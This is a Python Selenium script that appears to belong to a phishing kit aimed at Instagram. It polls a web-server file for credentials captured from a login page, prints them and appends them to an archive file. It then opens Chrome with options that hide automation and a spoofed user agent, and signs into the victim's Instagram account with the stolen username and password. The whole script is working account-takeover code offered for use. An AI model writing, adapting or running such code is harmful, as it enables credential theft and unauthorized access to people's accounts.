from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
import time
import os
import tempfile  # ✅ For unique user-data-dir

# File paths
creds_file = "/var/www/html/creds.txt"
all_creds_file = "/var/www/html/all_creds.txt"

print("🔁 Waiting for user to login on the web page...")

# Wait until creds.txt exists and has valid data
while True:
    if os.path.exists(creds_file) and os.path.getsize(creds_file) > 0:
        with open(creds_file, "r") as file:
            lines = [line.strip() for line in file if ":" in line and line.strip()]
            if lines:
                last_line = lines[-1]
                break
    time.sleep(2)

# Extract credentials
username, password = last_line.split(":", 1)
print(f"✅ Credentials captured: {username}:{password}")

# Append to all_creds.txt
with open(all_creds_file, "a") as f:
    f.write(f"{username}:{password}\n")

# Clear creds.txt
with open(creds_file, "w") as f:
    f.write("")

# Setup Chrome options
options = Options()
options.add_argument("--disable-infobars")
options.add_argument("--no-sandbox")
options.add_argument("--disable-dev-shm-usage")
options.add_argument("--disable-extensions")
options.add_argument("--start-maximized")
options.add_argument("--lang=en-US")
#options.add_argument("--headless=new")
options.add_argument("user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/115.0.0.0 Safari/537.36")
options.add_experimental_option("excludeSwitches", ["enable-automation"])
options.add_experimental_option("useAutomationExtension", False)
options.add_experimental_option("detach", True)

# ✅ Use unique temp profile directory to avoid session conflict
temp_user_data_dir = tempfile.mkdtemp()
options.add_argument(f"--user-data-dir={temp_user_data_dir}")

# Launch Chrome
driver = webdriver.Chrome(options=options)

# Open Instagram login
driver.get("https://www.instagram.com/accounts/login/")
time.sleep(5)

# Fill login form
driver.find_element(By.NAME, "username").send_keys(username)
driver.find_element(By.NAME, "password").send_keys(password + Keys.RETURN)

# Wait and open user's profile
time.sleep(10)
driver.get(f"https://www.instagram.com/{username}/")
